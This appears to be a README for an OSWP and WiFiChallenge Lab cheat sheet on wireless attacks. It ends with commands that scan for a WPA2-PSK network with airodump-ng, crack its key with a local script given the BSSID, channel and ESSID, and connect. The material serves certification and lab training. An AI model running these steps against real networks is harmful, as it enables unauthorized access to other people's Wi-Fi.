# OSWP / WiFiChallenge Lab Cheat Sheet

**Live site: https://mahdiesta.github.io/oswp/**

Interactive cheat sheet for WiFiChallenge Lab 2.0 (challenges 00-17) and OSWP prep, covering Open, WEP, WPS, WPA2-PSK, WPA3-SAE, and WPA2/WPA3-Enterprise attacks.

- [Open the cheat sheet](https://mahdiesta.github.io/oswp/)
- Source: [index.html](index.html)





# 1. scan to get BSSID / CH / ESSID of a WPA2 PSK target
sudo airodump-ng --band abg wlan0

# 2. crack it (just pass BSSID, channel, ESSID)
sudo bash /home/user/clientless.sh F0:9F:C2:71:22:13 8 wifi-event

# 3. optionally connect + prove access
sudo bash /home/user/clientless.sh F0:9F:C2:71:22:13 8 wifi-event connect
